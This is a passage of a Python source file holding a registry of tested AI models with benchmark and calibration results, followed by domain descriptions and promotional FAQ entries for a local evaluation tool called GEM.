    ("gemma4-26b", "gemma4:26b", "Google", "dense", "Dense Transformers", "blue", "Text (Sparse MoE 26B-A4B, 3.8B active)", ["007", "008", "012", "013", "014", "016"], ["F5", "F8"], "Flagship MoE target & blind 26B control", "95.5% calibration acc (0/100 overconfident errors, 100% SGR); N=300 hard 53.7% -> 70.7% (58:7, p=4.27e-11); N_eff=18.00B (4.74x active FLOPs)."),
    ("gemma4-12b", "gemma4:12b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 12B)", ["004", "007", "008", "012"], [], "High-capacity dense scale anchor", "91.0% calibration acc, 0/100 overconfident errors, 0.0075 AURC, 99.4% VA gate @ 78.5% cov; 12B anchor for 100x scale tomography."),
    ("gemma4-e4b", "gemma4:e4b", "Google", "dense vision", "Dense + Non-Clinical Vision", "blue", "Multimodal (Dense 4.5B / 8B PLE + Vision)", ["004", "007", "008", "009", "010", "011", "017", "019", "021", "023", "024", "025", "027", "032"], ["F5", "F6", "F21", "F35"], "Cross-family peer, GBNF oracle, Zoe-1 v3.0 backbone & vision target", "87.5% calibration acc; 126/200 Entry 024 peer; 79/100 Entry 027 free-form peer (47/50 GSM8K); 4/4 Zoe+GBNF; Zoe-1 v3.0 (5 F16 LoRAs incl. lumen_voice + SHA-384 voice_genome): 60/60 blind OOD/FP (0% FPR), garak 48/50 (96.0%); Entry 025 Track B: 114/200 (57.0%) clean vision, 67/75 (89.3%) blind guesses (clinical_action_authorized=False)."),
    ("gemma4-e2b", "gemma4:e2b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 2.3B / 5.1B PLE)", ["001", "005", "007", "008"], ["F4", "F5"], "Compact scout & ceiling-saturation control", "Exposed negative differential entropy (F4: h=-1.220 bits) and 42.5% spikes; tanh c=5.0 lifted raw BSS -0.062 -> +0.299."),
    ("gemma3-1b", "gemma3:1b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 1.0B)", ["008", "019"], [], "1B scale-ladder & overconfidence control", "Scale-ladder rung 1 (mean A_0.12=1.315); Entry 019 micro-control 2/12 (16.7%) with overconfident Phi_4=0.9156."),
    ("gemma3-270m", "gemma3:270m", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 268M)", ["008", "019"], [], "Sub-300M competence floor canary", "Caught by Layer-0 anchor guard (93.5% outside-X collapse); Entry 019 micro-control 1/12 (8.3%, Phi_4=0.8054)."),
    ("gemma2-2b", "gemma2:2b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 2.6B Soft-Capped)", ["007", "008"], ["F5"], "Logit soft-cap mechanism control", "Native attn=50/final=30 soft-capping cut p1>0.9995 spikes 21.25x (42.5% -> 2.0%) and lifted Vasicek h(X) +4.320 bits."),
    ("ministral-3-8b", "ministral-3:8b", "Mistral", "dense", "Dense Transformers", "blue", "Text (Dense 8B)", ["004", "007", "016", "023", "024", "027"], ["F15", "F16", "F17", "F18", "F28"], "Zero-lineage dense target & cross-model benchmark", "Entry 016: 24:0 (Holm p=7.2e-7). Entry 023 VPIN 0.9688 AUROC vs Nature SE 0.6917. Entry 027 Non-MCQ: VPIN 0.9182 AUROC (1.0000 GSM8K), M7 93/100 vs M2 Placebo 86/100 (7:0, p=0.0156)."),
    ("phi4-14b", "phi4:14b", "Microsoft", "dense", "Dense Transformers", "blue", "Text (Dense 14B STEM)", ["017", "023", "024", "027"], [], "Zero-lineage STEM target & OOF scout", "Entry 017A: 42 -> 54/90 (12:0, Holm p=0.00146, Brier -21.4%). Entry 024 top scout (138/200); Entry 027 non-MCQ scout 93/100 (48/50 GSM8K, 45/50 HumanEval)."),
    ("granite4-3b", "granite4:3b", "IBM", "dense", "Dense Transformers", "blue", "Text (Dense 3B)", ["001", "004", "006", "009", "010", "017"], ["F6", "F7"], "Enterprise scout & proxy/taint target", "Entry 017A: 22 -> 34/90 (12:0, Holm p=0.00146). Entry 009 surgical proxy F1 0.402 -> 0.867 (-41.95% peer tokens)."),
    ("qwen35-4b", "qwen3.5:4b", "Alibaba", "dense vision", "Dense + Non-Clinical Vision", "blue", "Multimodal (Dense 4B + Vision)", ["001", "004", "006", "009", "010", "023", "024", "025", "027"], ["F6", "F21"], "Cross-family peer & vision comparator", "85.0% calibration acc; Entry 024 130/200 peer; Entry 027 free-form peer 77/100; Entry 025 Track B: 119/200 (59.5%) clean vision, 32/75 (42.7%) blind guesses (clinical_action_authorized=False)."),
    ("qwen3-coder-30b", "qwen3-coder:30b", "Alibaba", "dense", "Dense Transformers", "blue", "Text (Sparse MoE 30B)", ["011", "015", "016", "017"], ["F8"], "Zero-lineage 30B MoE target & F8 control", "Entry 016: 40 -> 55/90 (15:0, Holm p=0.000244, Brier -30.8%). Exposed F8 unweighted dilution on Entry 014/015."),
    ("gpt-oss-20b", "gpt-oss:20b", "OpenAI-OSS", "dense", "Dense Transformers", "blue", "Text (Harmony 20B Reasoning)", ["004", "011", "014", "015"], [], "Harmony reasoning generalist & referee", "Entry 011: 100% (48/48) on specialist arena; Entry 015 v2.3 OOF competence referee (99.93% weight vs qwen3-coder:30b)."),
    ("tinyllama-1-1b", "tinyllama:1.1b", "TinyLlama", "dense", "Dense Transformers", "blue", "Text (Dense 1.1B Q4_0)", ["022", "023", "024"], ["F13", "F14"], "Hallucination autopsy & LoRA baseline", "8/8 fake hallucinations & 8/8 snowballs solo; Entry 022 full stack 24/24; Entry 023 NO_TRADE 29 -> 45/100 (20:4, Holm p=0.0093)."),
    ("nemotron-3-nano-4b", "nemotron-3-nano:4b", "NVIDIA", "ssm", "State-Space / SSM", "black", "Text (Mamba-2 Hybrid SSM, 4.0B Q4_K_M)", ["004", "007", "016", "017", "024"], ["F17"], "Zero-lineage non-Transformer target", "Entry 016: 18:0 zero-lineage transfer. Entry 024 (N=200): M8 123/200 vs Placebo 113/200 (Holm p=0.0381) & Base 109/200 (Holm p=0.0468); VPIN 0.9359 AUROC (1.0000 ARC-C). Note: 30b-a3b excluded pre-run (21 GiB RAM OOM)."),
    ("gemini-3-5-flash-lite", "gemini-3.5-flash-lite", "Google Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, adaptive thinking)", ["015", "017"], ["F9"], "Primary closed-cloud steering target", "Entry 015: 86.7% -> 96.7% (10:1, p=0.0117, -23% thoughts); exposed F9 server thoughts=0 dropouts (23x error odds). Entry 017B 45 -> 48/60 (-66.4% thoughts)."),
    ("gemini-3-flash-preview", "gemini-3-flash-preview", "Google Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, Pro-tier preview)", ["015"], [], "Heavier cloud ceiling reference", "Entry 015 matched control reached 19/20 (95.0%) before Free Tier 20 req/day quota, benchmarked against steered flash-lite (96.7%)."),
    ("deepseek-v4-pro", "deepseek-v4-pro", "DeepSeek Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, thinking=disabled)", ["017"], [], "Competing commercial cloud #2 target", "Entry 017A: 61 -> 81/90 (67.8% -> 90.0%, 21:1, Holm p=6.58e-5, 95.6% cov). Entry 017B cross-cloud stereo 0.896 AUROC, 38 -> 41/60."),
    ("deepseek-flash", "deepseek-flash", "DeepSeek Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, thinking=enabled)", ["017"], [], "Closed-cloud reasoning token monitor", "Entry 017A: 88 -> 89/90 (98.9%), blind AUROC 0.977, Spearman rho=+0.4557 vs hidden reasoning_tokens (replicated at +0.4248 in Track B)."),
    ("faster-whisper-base-en", "faster-whisper-base.en", "SYSTRAN / OpenAI", "voice", "Voice / Speech ASR", "pink", "Speech ASR (74M Seq2Seq CTranslate2)", ["025"], ["F19", "F20"], "Primary Voice ASR target", "Entry 025 (N=200): 0.061 clean WER -> 0.540 AMI far-field; hallucinated 'You' on 24/30 (80.0%) silence traps (F19: 1-Phi_4 inverted to 0.2107)."),
    ("faster-whisper-tiny-en", "faster-whisper-tiny.en", "SYSTRAN / OpenAI", "voice", "Voice / Speech ASR", "pink", "Speech ASR (39M Seq2Seq CTranslate2)", ["025"], ["F19"], "Small-scale ASR trap comparator", "Entry 025 (N=200): 0.065 clean WER, 0/30 silence phantoms; base-vs-tiny scale gap hit 0.9041 error AUROC (1.0000 on phantom traps)."),
    ("wav2vec2-base-960h", "facebook/wav2vec2-base-960h", "Meta", "voice", "Voice / Speech ASR", "pink", "Speech ASR (95M Pure-CTC Acoustic)", ["025"], ["F20"], "Pure-CTC acoustic peer", "Entry 025 (N=200): 0/30 silence phantoms (0.0%), yet F20 0 dB acoustic cliff drove WER to 0.720 vs Whisper 0.137; anchors Audio VPIN (0.9588 AUROC)."),
    ("moonshine-base", "UsefulSensors/moonshine-base", "Useful Sensors", "voice", "Voice / Speech ASR", "pink", "Speech ASR (62M Edge Seq2Seq)", ["025"], ["F19", "F20"], "Cross-architecture edge ASR peer", "Entry 025 (N=200): best clean WER (0.041) and 0/30 silence phantoms (0.0%), anchoring 3-family Cross-Arch Audio VPIN (3/3 Holm p=0.0015)."),
    ("embeddinggemma-latest", "embeddinggemma:latest", "Google", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Offline topical RAG bi-encoder (256d MRL)", "Entry 019: 0.9968 (768d) -> 0.9949 (256d, 12/12 R@1) topical RAG AUROC, 0 NaNs; collapsed to 0.354-0.486 on F11 polarity swaps."),
    ("embeddinggemma-biomed-latest", "embeddinggemma-biomed:latest", "Google / GEM", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Non-clinical biomed RAG bi-encoder", "Entry 019: 0.9987 topical RAG AUROC at 512d/256d (12/12 R@1, advisory non-clinical RAG only); shares F11 polarity blindness."),
    ("qwen3-embedding-0-6b", "qwen3-embedding:0.6b", "Alibaba", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Cross-family RAG embedding peer", "Entry 019: 0.9981 (768d) -> 0.9962 (256d, 12/12 R@1) topical RAG AUROC; confirms 3-model F11 polarity collapse (0.3750 mean)."),
    ("medgemma2-latest", "medgemma2:latest", "Google", "vision", "Non-Clinical Vision", "blue", "Non-Clinical Vision (MedGemma 2, advisory_only)", ["011", "025"], ["F21", "F22"], "Primary non-clinical medical vision target", "Entry 025 Track B (N=200): 108/200 (54.0%) clean, 183/200 (91.5%) blind guesses (Phi_4=0.9687), 26/200 (13.0%) Clever-Hans flips (15 broken, 10 rescued), native 1-Phi_4 0.4671 AUROC."),
    ("pubmed-clip-vit-base-patch32", "flaviagiammarino/pubmed-clip-vit-base-patch32", "Hugging Face", "vision", "Non-Clinical Vision", "blue", "Non-Clinical Vision (Contrastive CLIP Dual-Encoder)", ["025"], ["F21"], "Contrastive blind-guess resistance peer", "Entry 025 Track B (N=200): 84/200 (42.0%) clean, only 18/200 (9.0%) blind guesses (A_tau=2.240, Phi_4=0.6734); anchors 0.7809 Cross-Family Vision VPIN (Holm p=0.0020)."),
    ("functiongemma-latest", "functiongemma:latest", "Google", "lora", "LoRA Patched", "black", "Text Tool Router (268M Q8_0 Base)", ["019", "020", "021"], ["F10", "F12"], "Zero-shot edge tool-router baseline", "Entry 019: 50.0% clean acc with 14/18 (77.8%) F10 raw shell_exec spillover, 14/14 blocked by ABLATION dominator firewall."),
    ("gem-functiongemma-latest", "gem-functiongemma:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text Tool Router (268M Rank-8 LoRA Q8_0)", ["020", "021"], ["F10", "F12"], "Bundled 1.41 MB edge coprocessor", "Entry 020: 9/24 -> 23/24 (14:0, p=0.000122), spillover 10/24 -> 0/24. Entry 021 F12 fix hit 24/24 (100.0%) and 0/24 spillover in 0.74s install."),
    ("gem-tinyllama-calibrated", "gem-tinyllama-calibrated:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Q4_0 LoRA Merge)", ["022"], ["F14"], "Q4_0 quantization erasure control", "Entry 022 Stage 3a exposed F14: merging rank-8 deltas into 4-bit Q4_0 erased >90% of update (cos=0.091), leaving 8/8 fake hallucinations."),
    ("gem-tinyllama-f16lora", "gem-tinyllama-f16lora:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Mixed Q4_0+F16 GGUF v1)", ["022", "023", "024"], ["F14"], "Mixed-precision F16 LoRA v1", "48 F16-upcast tensors (cos=0.99997) cut Entry 022 solo traps 16/16 -> 4/16 (12:0, p=0.000488); flagged 61/100 unseen-MCQ over-refusals in Entry 023."),
    ("gem-tinyllama-f16lora-v2", "gem-tinyllama-f16lora-v2:latest", "Nuclide / GEM", "lora", "LoRA Patched", "black", "Text (1.1B Mixed Q4_0+F16 GGUF v2)", ["024"], ["F14"], "Replay-cured open-weights HF GGUF", "Entry 024 (N=100): eliminated false abstentions 61/100 -> 0/100 (p<1e-18), lifted acc 6 -> 28/100, kept 15/16 traps; published on Frontal-Lobe HF Hub."),
    ("studentrnt-convnext-eurosat", "Studentrnt/convnext-tiny-224-finetuned-eurosat-albumentations", "Indie HF (Studentrnt)", "earth community", "Satellite + Community", "blue", "Earth Vision (ConvNeXt-Tiny, 10-Class Sentinel-2)", ["026"], [], "Zero-blind-guess satellite ConvNeXt peer", "Entry 026 Track 1 (N=300): 89.5% clean EuroSAT acc (179/200) and 0.0% cloud whiteout / 0.0% dead-sensor static blind guesses (Phi_4 0.872 -> 0.509 -> 0.466)."),
    ("lpodina-swin-eurosat", "lpodina/swin-tiny-patch4-window7-224-finetuned-eurosat", "Indie HF (lpodina)", "earth community", "Satellite + Community", "blue", "Earth Vision (Swin-Tiny, 10-Class Sentinel-2)", ["026"], [], "Hierarchical vision transformer trap control", "Entry 026 Track 1 (N=300): 87.0% clean acc (174/200), yet 100.0% cloud whiteout (Phi_4=0.9994) and 100.0% static (Phi_4=0.9523) blind guesses."),
    ("haifald-vit-eurosat", "Haifald/vit-eurosat", "Indie HF (Haifald)", "earth community", "Satellite + Community", "blue", "Earth Vision (ViT-Base, 10-Class Sentinel-2)", ["026"], [], "Top-accuracy satellite ViT peer", "Entry 026 Track 1 (N=300): highest clean acc at 96.5% (193/200), yet 100.0% cloud whiteout blind guesses (Phi_4=0.9912) and 18.0% static blind guesses."),
    ("lalla123-resnet50-eurosat", "lalla123/resnet-50-finetuned-eurosat", "Indie HF (lalla123)", "earth community", "Satellite + Community", "blue", "Earth Vision (ResNet-50, 10-Class Sentinel-2)", ["026"], [], "Primary Satellite VPIN error-detection target", "Entry 026 Track 1 (N=300): 31.5% clean acc (63/200), flat Phi_4=0.178; Cross-Arch Satellite VPIN caught errors at 0.9991 AUROC (Holm p=0.0020) vs 0.5904 native 1-Phi_4."),
    ("noaa-coral-bleaching-vit", "NMFS-OSI/noaa-esd-coral-bleaching-vit-classifier-v1", "US Federal NOAA", "earth", "NOAA / Earth Vision", "blue", "Marine Vision (NOAA Fisheries ViT, CORAL / CORAL_BL)", ["026"], [], "US Federal marine-science ViT target", "Entry 026 Track 2 (N=100): 10.0% (5/50) blind guesses on camera/turbidity traps (Phi_4=0.7810, 47 CORAL / 3 CORAL_BL) and 22.0% (11/50) on non-coral satellite OOD (advisory_only=True)."),
    ("prithivmlmods-weather-siglip", "prithivMLmods/Weather-Image-Classification", "Indie HF (prithivMLmods)", "earth community", "Weather + Community", "blue", "Atmospheric Vision (5-Class Sky SigLIP)", ["026"], ["F23"], "Weather sky classifier & F23 control", "Entry 026 Track 2 (N=150): 78.0% clean acc, 0.8310 AUROC clean error 1-Phi_4 (AURC 0.0668), yet 34/50 (68.0%) camera-trap blind guesses (0.4912 trap AUROC, F23)."),
    ("amazon-chronos-t5-tiny", "amazon/chronos-t5-tiny", "Amazon Science", "earth", "Weather Time-Series", "black", "Time-Series (T5 4,096-Bin Tokenized Softmax)", ["026"], ["F24"], "Compact tokenized weather scale peer", "Entry 026 Track 3 (N=150 ERA5 hourly temps): anchors Tiny-vs-Small Scale JS (0.0114 clean -> 0.1101 on impulse spikes, 10x surge; 0.7336 noise+spike AUROC, F24)."),
    ("amazon-chronos-t5-small", "amazon/chronos-t5-small", "Amazon Science", "earth", "Weather Time-Series", "black", "Time-Series (T5 4,096-Bin Tokenized Softmax)", ["026"], ["F24"], "Primary probabilistic weather forecaster", "Entry 026 Track 3 (N=150 ERA5): 0.584 C clean MAE (Phi_4=0.1558); flatlines spike Phi_4 to 0.9966 while noise drops it to 0.0103 (0.8815 noise+spike AUROC, F24 bandpass law)."),
    ("nasa-smd-ibm-v01", "nasa-impact/nasa-smd-ibm-v0.1", "NASA SMD / IBM", "science", "Gov & Science LMs", "pink", "Space Science MLM (RoBERTa Encoder)", ["026"], [], "NASA space-science MLM target", "Entry 026 Track 4A (N=150): 33.0% masked NASA QA recovery; single-model 1-Phi_4 separated real NASA science from scrambled word-salad at 0.8096 AUROC (p=0.0005, AURC 0.1410)."),
    ("nasa-smd-ibm-distil-v01", "nasa-impact/nasa-smd-ibm-distil-v0.1", "NASA SMD / IBM", "science", "Gov & Science LMs", "pink", "Space Science MLM (DistilRoBERTa Encoder)", ["026"], [], "Distilled NASA science peer", "Entry 026 Track 4A (N=150): 16.0% masked NASA QA recovery; forms distilled cross-scale peer alongside full NASA SMD RoBERTa and ETH ClimateBERT."),
    ("eth-climatebert", "climatebert/distilroberta-base-climate-f", "ETH Zurich / UZH", "science", "Gov & Science LMs", "pink", "Climate Science MLM (DistilRoBERTa Encoder)", ["026"], [], "University climate-science MLM peer", "Entry 026 Track 4A (N=150): 31.0% masked NASA QA recovery; cross-domain Jaccard VPIN against NASA SMD scored 0.5934 AUROC vs 0.8096 single-model 1-Phi_4."),
    ("mit-ast-audioset", "MIT/ast-finetuned-audioset-10-10-0.4593", "MIT CSAIL", "voice science", "Bioacoustics / MIT AST", "pink", "Audio Spectrogram Transformer (527 AudioSet Classes)", ["026"], [], "Explicit null-class bioacoustics proof", "Entry 026 Track 4B (N=100: 70 ESC-50 + 30 dead-mic traps): 0/30 (0.0%) blind guesses; explicitly predicted Static (20/30) and Silence (10/30) via null classes."),
    ("rostlab-prot-bert", "Rostlab/prot_bert", "TU Munich (Rostlab)", "science", "Gov & Science LMs", "pink", "Protein Language Model (BERT MLM, 20 Amino Acids)", ["026"], ["F25"], "University protein-LM sharpness benchmark", "Entry 026 Track 4C (N=150 UniProt + random AA): 80.0% masked AA recovery; single-model 1-Phi_4 reached 0.9992 AUROC (p=0.0005, AURC 0.0644) while VPIN inverted (F25)."),
    ("biohub-esm2-8m", "biohub/esm2_t6_8M_UR50D", "EvolutionaryScale / Biohub", "science", "Gov & Science LMs", "pink", "Protein Language Model (ESM-2 8M MLM)", ["026"], ["F25"], "Small protein-LM capacity-gap control", "Entry 026 Track 4C (N=150): 18.0% masked AA recovery; uniform noise collapse paired with capacity gap vs ProtBERT (80%) drove F25 VPIN inversion (0.1668 AUROC)."),
    ("biohub-esm2-35m", "biohub/esm2_t12_35M_UR50D", "EvolutionaryScale / Biohub", "science", "Gov & Science LMs", "pink", "Protein Language Model (ESM-2 35M MLM)", ["026"], ["F25"], "Mid-scale protein-LM peer", "Entry 026 Track 4C (N=150): 30.0% masked AA recovery; single-model 1-Phi_4 reached 0.9646 AUROC (p=0.0005, AURC 0.0760) separating real proteins from random AA noise."),
    ("ti-resnet50", "TexasInstruments/ResNet-Classification (resnet50-v1)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge ImageNet-1K CNN (ONNX cl-mh6001, FP32 + INT8)", ["028"], [], "TI Sitara residual CNN baseline", "Entry 028 (N=300): 81.0% FP32 & 81.0% INT8 (0.0 pp drift), 0/100 dead-camera blind guesses; Cross-Arch TI VPIN hit 0.9475 AUROC vs 0.8892 native (Holm p=0.0020)."),
    ("ti-mobilenetv3", "TexasInstruments/MobileNetV3-Classification (large)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Depthwise CNN (ONNX cl-mh6025, FP32 + INT8)", ["028"], ["F26", "F27"], "Low-wattage AM62A depthwise CNN & INT8 dyno proof", "Entry 028: 83.5% FP32 (7.3 ms, 0/100 traps); per-tensor INT8 crashed to 54.0% (-29.5 pp, Phi_4 0.327), rescued to 79.0% (+25.0 pp, 6.0 MB) via per-channel QDQ INT8."),
    ("ti-convnext-tiny", "TexasInstruments/ConvNeXt-Classification (tiny)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Modern Pure ConvNet (ONNX cl-mh6034, FP32 + INT8)", ["028"], [], "Zero-drift INT8 industrial ConvNet", "Entry 028 (N=300): 85.0% FP32 & 85.0% INT8 (0.0 pp drift, 0/100 traps); VPIN hit 0.9206 AUROC vs 0.8571 native while Phi_4 flagged subtle -0.084 INT8 softening."),
    ("ti-vit-b16", "TexasInstruments/ViT-Classification (vit_b_16)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Pure Vision Transformer (ONNX cl-mh6030, FP32 + INT8)", ["028"], ["F26"], "High-capacity AM68A/AM69A scene ViT", "Entry 028 (N=300): 86.0% FP32 (0/100 traps, VPIN 0.9126); static INT8 dropped -6.5 pp to 79.5% (80.0% per-channel) with -0.206 zero-label Phi_4 alert."),
    ("ti-dino-vits16", "TexasInstruments/DINO-Classification (dino_vits16)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Self-Supervised ViT (ONNX cl-mh6016, FP32 + INT8)", ["028"], ["F26"], "Self-supervised edge ViT linear head", "Entry 028 (N=300): 83.0% FP32 (0/100 traps, VPIN 0.9330); static per-tensor INT8 dropped -9.0 pp to 74.0%, recovered +3.5 pp to 77.5% via per-channel QDQ."),
    ("ti-dinov2-vits14", "TexasInstruments/DINOv2-Classification (vits14_lc)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "blue", "Edge Foundation ViT (ONNX cl-mh6010, FP32 + INT8)", ["028"], ["F26", "F27"], "Top-accuracy TI EdgeAI classifier", "Entry 028 (N=300): highest clean acc at 87.5% FP32 (0/100 traps, 0.9997 trap AUROC); per-channel INT8 lifted 81.5% -> 85.0% (+3.5 pp, 24.7 MB)."),
    ("ti-yolo26n", "TexasInstruments/YOLO26-Detection (yolo26n)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge NMS-Free YOLO Detector (ONNX od-mh8015, 640px)", ["028"], [], "Compact zero-phantom NMS-free YOLO", "Entry 028 Track 2 (N=150 COCO + traps): 0.731 precision, 0.532 F1@0.50 (75 ms CPU), and 0/50 dead-camera phantom obstacles (Det VPIN 0.8111)."),
    ("ti-yolo26s", "TexasInstruments/YOLO26-Detection (yolo26s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge NMS-Free YOLO Detector (ONNX od-mh8016, 640px)", ["028"], [], "Top-performing zero-phantom TI detector", "Entry 028 Track 2 (N=150): #1 overall TI detector at 0.626 F1@0.50 (0.752 precision) with 0/50 dead-camera phantom obstacles (max trap score 0.000)."),
    ("ti-yolox-tiny", "TexasInstruments/YOLOX-Detection (yolox_tiny)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge Anchor-Free CNN Detector (ONNX od-mh8010, 416px)", ["028"], [], "Compact YOLOX CNN + upstream bug audit", "Entry 028 & 028B: patched v0.1.0 hit 0.532 F1 (1/50 traps @0.25, 0/50 @0.50, Det VPIN 0.8847); exposed TI prepare_model.py (F1=0.000) & YAML (-9.4 F1) bugs."),
    ("ti-yolox-s", "TexasInstruments/YOLOX-Detection (yolox_s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "black", "Edge Anchor-Free CNN Detector (ONNX od-mh8011, 640px)", ["028"], [], "High-F1 YOLOX CNN + upstream fix proof", "Entry 028 & 028B: patched v0.1.0 hit 0.597 F1@0.50 (10/50 umbrella phantoms @0.25, 0/50 @0.50, Det VPIN 0.8748); fixed +6.6 F1 over TI shipped YAML."),
    ("ti-detr-r50", "TexasInstruments/DETR-Detection (detr_resnet50)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "pink", "Edge Detection Transformer (ONNX od-mh8045, 800px)", ["028"], [], "Zero-phantom set-based Detection Transformer", "Entry 028 Track 2 (N=150): 0.537 F1@0.50 on untouched COCO val2017 and 0/50 dead-camera phantom obstacles (max trap score 0.000; Det VPIN 0.8783)."),
    ("ti-rtdetrv2-s", "TexasInstruments/RT-DETRv2-Detection (rtdetrv2_s)", "Texas Instruments", "edgeai", "TI EdgeAI ONNX", "pink", "Edge Hybrid RT-DETR (ONNX od-mh8056, 640px)", ["028"], ["F26"], "High-recall hybrid transformer & F26 trap proof", "Entry 028 & 028B: highest recall (0.604, 0.538 F1), yet 26/50 dead-camera phantoms in [0.25, 0.47]; cut to 0/50 via 0.50 floor (0.626 F1), VPIN (0.616 F1), or <0.2 ms watchdog."),
    ("bicameral-os-qwen25-05b-lora", "Frontal-Lobe/bicameral-os-qwen25-05b-lora", "Nuclide / GEM", "lora", "LoRA Patched", "blue", "OS Command Specialist (2.17 MB F16 GGUF LoRA)", ["038"], ["F14"], "Open-weight 2.17 MB F16 LoRA for Core-3 gated OS commands", "Preserves 99.996% alignment in 16-bit where 4-bit erases 85.7% (F14), lifting valid OS command syntax from 0% to 100% under grammar constraints; SHA-384 3cb685a8."),
    ("tiny-zoe-q015-edge", "Tiny Zoe Q0.15 Edge Verifier (1.4 MB)", "Nuclide / Zoe", "edgeai", "Edge Verifier", "black", "Cache-Resident Fixed-Point Edge Verifier (1.4 MB)", ["038"], [], "1.4 MB edge witness paired with 12-model laptop pack", "Fits inside CPU cache alongside 12 live local laptop models with zero disk swap, verifying cross-family safety bounds in deterministic fixed-point arithmetic."),
]

# Real-world deployment context across 25 public scientific, government & TI EdgeAI repositories
FIELD_GUIDE_DOMAINS: list[tuple[str, str, str]] = [
    ("all", "All 25 Models", "All 15 Entry 026 scientific/public-sector models plus 10 executable Texas Instruments EdgeAI ONNX repositories (Entries 026 & 028, 7,500+ local runs) with real-world deployment context and verified fixes."),
    ("texas-instruments", "Texas Instruments (10)", "Official Texas Instruments EdgeAI ModelZoo ONNX repositories targeting Sitara AM62A/AM68A/AM69A and Jacinto TDA4VM edge cameras, robotics, and ADAS research (4,500 primary + 3,000+ fix runs; 4/4 Holm p = 0.0020)."),
    ("government", "Government (3)", "US Federal NOAA Fisheries coral reef surveys and NASA Science Mission Directorate + IBM space-science literature archives."),
    ("university", "University (3)", "ETH Zurich climate-disclosure screening, MIT CSAIL 527-class acoustic sensing, and Technical University of Munich protein sequence modeling."),
    ("satellite", "Satellite (4)", "ESA Copernicus Sentinel-2 RGB land-cover mapping used in agriculture, deforestation alerts, urban monitoring, and flood response."),
    ("weather", "Weather (3)", "Probabilistic hourly atmospheric forecasting over ERA5 reanalysis (energy demand & grid planning) plus outdoor road-weather sky cameras."),
    ("audio", "Audio (1 + 4 ASR)", "MIT CSAIL 527-class bioacoustics and environmental sound arrays with explicit Static and Silence classes, compared against Entry 025 speech ASR."),
    ("protein", "Protein (3)", "Computational amino-acid conservation, mutational variant pre-screening, and enzyme sequence analysis over UniProt (wet_lab_validation_required=True)."),
]


# Concise real-world deployment context for every model card in the 60-model Registry


GEO_FAQS: dict[str, list[tuple[str, str]]] = {
    "home": [
        (
            "What is Operational Metacognition Research?",
            "Operational Metacognition Research evaluates next-token probabilities, cross-family disagreement, static program-analysis claim graphs, and conformal NO_TRADE gates across 62 tested checkpoints (dense transformers, Mamba-2 SSM, speech ASR, embeddings, non-clinical vision, satellite/weather/NOAA models, NASA/Climate/MIT/protein models, 13 Texas Instruments EdgeAI ONNX models, LoRA patches, and 4 closed-cloud endpoints), backed by 48 published papers, 82 zero-residual SymPy proofs, 40 SHA-384 sealed studies, and 43 logged counterexample families (F1-F43c).",
        ),
        (
            "What is GEM?",
            "GEM is the 100% free GNU GPL v3.0 native Linux GTK3, Apple macOS Swift, and Windows C# WPF optical workbench for AI labs, air-gapped enterprises, and federal Band 14 field teams, uniting a 4-core Intel CPU AI OS, 12 zero-swap local models, live probability optics (A_tau, Phi_4), 0.38-microsecond C99 safety checks, zero paywall gates, and SHA-384 SQLite WAL ledgers.",
        ),
        (
            "How does GEM support FirstNet Band 14, GETS/WPS, CISA Cyber Hygiene, ITDRC, and FEMA operations?",
            "Eligible emergency and public-safety personnel can access 700 MHz Band 14 through AT&T with proof of ID via a FirstNet SIM at no extra surcharge, alongside CISA GETS/WPS priority comms and CISA Cyber Hygiene perimeter scanning. GEM runs 100% locally with zero cloud egress so Band 14 links stay clear for priority dispatch, complements CISA Cyber Hygiene with local AI backdoor vetting and SARIF 2.1.0 exports, and boots from offline USB kits for ITDRC and FEMA field deployments. Independent software; not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
    ],
    "gem": [
        (
            "Does GEM touch target model weights during routing or steering?",
            "No. Routing, NO_TRADE gating, cross-family steering, and dominator taint quarantine operate strictly at inference time without touching target weights (advisory_only=True). Optional offline LoRA patching only edits local user-owned GGUF files on disk.",
        ),
        (
            "Can GEM run with zero API keys and zero model downloads?",
            "Yes. Run gem-dashboard demo to replay all 5 verified Operational Metacognition experiments offline with full SHA-384 chain verification and Optics Canvas playback.",
        ),
        (
            "How does GEM operate on FirstNet Band 14, GETS/WPS, ITDRC, and FEMA field kits?",
            "GEM executes 12 live local AI models, the 0.38-microsecond C99 safety kernel, unlocked GNU GPL v3.0 tooling with zero license keys, and loopback voice/video comms strictly on local hardware (127.0.0.1) with zero cloud API traffic. That preserves 700 MHz FirstNet Band 14 (provisioned via AT&T SIM with proof of ID at no extra surcharge) and GETS/WPS priority bandwidth during ITDRC and FEMA disaster operations. GEM is independent software and is not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
        (
